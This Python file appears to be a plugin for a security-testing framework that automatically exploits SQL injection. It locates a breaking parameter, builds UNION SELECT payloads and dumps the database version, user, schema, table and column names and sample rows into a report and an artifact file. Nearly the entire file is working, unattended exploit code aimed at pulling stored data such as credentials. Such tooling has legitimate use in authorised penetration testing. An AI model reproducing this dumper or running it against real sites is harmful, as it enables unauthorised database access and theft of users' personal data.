"""SQL injection, carried through to the data.

The chain runs unattended: find the parameter that breaks, decide whether the
quote is needed, count the columns with ORDER BY, build a UNION that renders,
find the column that takes text, then pull version, schema name, user, table
names, column names and a few rows. Everything lands in the evidence and in an
artifact file, so the operator never opens a second tool.

The endpoint list is only a hint: when the crawl produced nothing, the target
URL from the run configuration is used, because a full URL is worth testing even
when nothing links to it.
"""

from __future__ import annotations

import re
from urllib.parse import parse_qsl, urlencode, urlsplit, urlunsplit

from core.poc_api import PocContext, PocPlugin, Status
from core.plugin_api import Severity

MAX_ENDPOINTS = 4
MAX_PARAMS = 10
MAX_COLUMNS = 12
MAX_TABLES = 12
MAX_COLUMNS_PER_TABLE = 15
MAX_ROWS = 5

MARKERS = (
    "you have an error in your sql syntax",
    "sql syntax",
    "warning: mysql",
    "mysqli_sql_exception",
    "unclosed quotation mark",
    "quoted string not properly terminated",
    "syntax error at or near",
    "pg_query(",
    "sqlite3.operationalerror",
    "sqlstate[",
    "ora-0",
    "unknown column",
)
SPACE = " "
SEP = "~"


def _marker(text: str) -> str:
    low = text.lower()
    for marker in MARKERS:
        if marker in low:
            return marker
    return ""


def _rebuild(url: str, name: str, value: str) -> str:
    parts = urlsplit(url)
    pairs = parse_qsl(parts.query, keep_blank_values=True)
    rebuilt = [(key, value if key == name else old) for key, old in pairs]
    return urlunsplit((parts.scheme, parts.netloc, parts.path,
                       urlencode(rebuilt), ""))


def _value(url: str, name: str) -> str:
    for key, value in parse_qsl(urlsplit(url).query, keep_blank_values=True):
        if key == name:
            return value
    return ""


def _extract(text: str):
    found = re.findall(re.escape(SEP) + "([^" + re.escape(SEP) + "]*)" + re.escape(SEP), text)
    return [item.strip() for item in found if item.strip()]


def _artifact(ctx: PocContext, name: str, text: str) -> None:
    for attr in ("write_artifact", "artifact", "save_artifact"):
        method = getattr(ctx, attr, None)
        if callable(method):
            try:
                method(name, text)
                return
            except Exception:
                continue


class SqliDump(PocPlugin):
    id = "poc.sqli_dump"
    name = "SQL injection (extraction)"
    description = "Confirms the break, then reads version, schema, tables and rows."
    version = "1.0.0"
    order = 42
    needs = ("crawl",)

    def run(self, ctx: PocContext) -> None:
        targets = [item.url for item in ctx.endpoints() if item.params]
        own = ctx.config.get("url")
        if isinstance(own, str) and own and own not in targets:
            targets.insert(0, own)

        for url in targets[:MAX_ENDPOINTS]:
            found = self._break(ctx, url)
            if found is None:
                continue
            name, quote, base = found
            self._exploit(ctx, url, name, quote, base)
            return

        ctx.emit(
            title="No injectable parameter found by extraction",
            severity=Severity.INFO, status=Status.OBSERVED, confidence="low",
            category="poc.sqli", url=str(own or ""), method="GET",
            description="Every parameter of every candidate endpoint was tried "
                        "with an opening quote and none produced a database error.",
            impact="Nothing to extract on these endpoints.",
            remediation="Add a parameter or a login if the surface is behind one.",
            cwe="CWE-89", owasp="A03:2021", tags=["sqli", "extraction"])

    # -- discovery ------------------------------------------------------- #

    def _break(self, ctx: PocContext, url: str):
        base = ctx.http.get(url)
        if base is None or base.blocked or base.error or ctx.is_soft(base):
            return None
        if _marker(base.text):
            return None

        for name in [k for k, _ in parse_qsl(urlsplit(url).query,
                                            keep_blank_values=True)][:MAX_PARAMS]:
            original = _value(url, name)
            for quote in ("'", '"', ""):
                broken = ctx.http.get(_rebuild(url, name, original + quote))
                if broken is None or broken.blocked or broken.error:
                    continue
                if not _marker(broken.text):
                    continue
                healed = ctx.http.get(_rebuild(url, name, original + quote + "-- -"))
                if healed is not None and not healed.error and not _marker(healed.text):
                    return name, quote, base
        return None

    # -- extraction ------------------------------------------------------ #

    def _union(self, url: str, name: str, original: str, quote: str,
               select: str) -> str:
        payload = f"{original}{quote}{SPACE}AND 1=2{SPACE}UNION{SPACE}SELECT{SPACE}{select}-- -"
        return _rebuild(url, name, payload)

    def _columns(self, ctx: PocContext, url: str, name: str,
                 original: str, quote: str) -> int:
        width = 0
        for count in range(1, MAX_COLUMNS + 1):
            probe = ctx.http.get(
                _rebuild(url, name, f"{original}{quote}{SPACE}ORDER BY {count}-- -"))
            if probe is None or probe.error or probe.blocked:
                break
            if _marker(probe.text) or ctx.is_soft(probe):
                break
            width = count
        return width

    def _text_column(self, ctx: PocContext, url: str, name: str,
                     original: str, quote: str, width: int) -> int:
        for index in range(width):
            cells = ["NULL"] * width
            cells[index] = f"0x{SEP.encode().hex()}"
            probe = ctx.http.get(self._union(url, name, original, quote,
                                             ",".join(cells)))
            if probe is None or probe.error or probe.blocked:
                continue
            if SEP in probe.text and not _marker(probe.text):
                return index
        return -1

    def _read(self, ctx: PocContext, url: str, name: str, original: str,
              quote: str, width: int, index: int, expression: str) -> str:
        cells = ["NULL"] * width
        cells[index] = (f"CONCAT(0x{SEP.encode().hex()},{expression},"
                        f"0x{SEP.encode().hex()})")
        probe = ctx.http.get(self._union(url, name, original, quote,
                                         ",".join(cells)))
        if probe is None or probe.error or probe.blocked:
            return ""
        values = _extract(probe.text)
        return values[0] if values else ""

    def _exploit(self, ctx: PocContext, url: str, name: str, quote: str,
                 base) -> None:
        original = _value(url, name)
        width = self._columns(ctx, url, name, original, quote)
        if not width:
            return
        index = self._text_column(ctx, url, name, original, quote, width)
        if index < 0:
            return

        def read(expression: str) -> str:
            return self._read(ctx, url, name, original, quote, width, index,
                              expression)

        version = read("@@version")
        schema = read("DATABASE()")
        user = read("USER()")
        tables_raw = read("GROUP_CONCAT(TABLE_NAME SEPARATOR 0x2c) FROM "
                          "information_schema.TABLES WHERE TABLE_SCHEMA=DATABASE()")
        tables = [item for item in tables_raw.split(",") if item.strip()][:MAX_TABLES]

        report = [f"parameter : {name}", f"quote     : {quote or 'none'}",
                  f"columns   : {width}", f"text col  : {index}",
                  f"version   : {version}", f"database  : {schema}",
                  f"user      : {user}", f"tables    : {', '.join(tables)}", ""]

        for table in tables[:3]:
            columns_raw = read(
                "GROUP_CONCAT(COLUMN_NAME SEPARATOR 0x2c) FROM "
                "information_schema.COLUMNS WHERE TABLE_SCHEMA=DATABASE() "
                f"AND TABLE_NAME=0x{table.encode().hex()}")
            columns = [item for item in columns_raw.split(",") if item.strip()]
            report.append(f"[{table}] {', '.join(columns)}")
            if not columns:
                continue
            picked = columns[:4]
            for offset in range(MAX_ROWS):
                row = read(
                    "CONCAT_WS(0x7c," + ",".join(picked) + ") FROM "
                    f"`{table}` LIMIT {offset},1")
                if not row:
                    break
                report.append(f"  {row}")
            report.append("")

        body = "\n".join(report)
        _artifact(ctx, "sqli-dump.txt", body)

        ctx.emit(
            title=f"SQL injection in '{name}' extracts database content",
            severity=Severity.CRITICAL, status=Status.CONFIRMED, confidence="high",
            category="poc.sqli", url=self._union(url, name, original, quote,
                                                 "NULL" * width),
            method="GET",
            evidence=ctx.evidence_block(base, base) + "\n\n=== extraction ===\n" + body,
            description=f"Parameter '{name}' is concatenated into the query. "
                        f"A UNION with {width} columns renders, and column "
                        f"{index} returns text, so the result set is fully "
                        f"readable through the page.",
            impact=f"Backend {version or 'database'} as {user or 'the app user'}, "
                   f"schema {schema or '?'}, {len(tables)} table(s) listed. "
                   f"Credentials and player data sit behind this.",
            remediation="Use prepared statements for every parameter and drop "
                        "the driver error output from production responses.",
            cwe="CWE-89", owasp="A03:2021", tags=["sqli", "union", "extraction"])
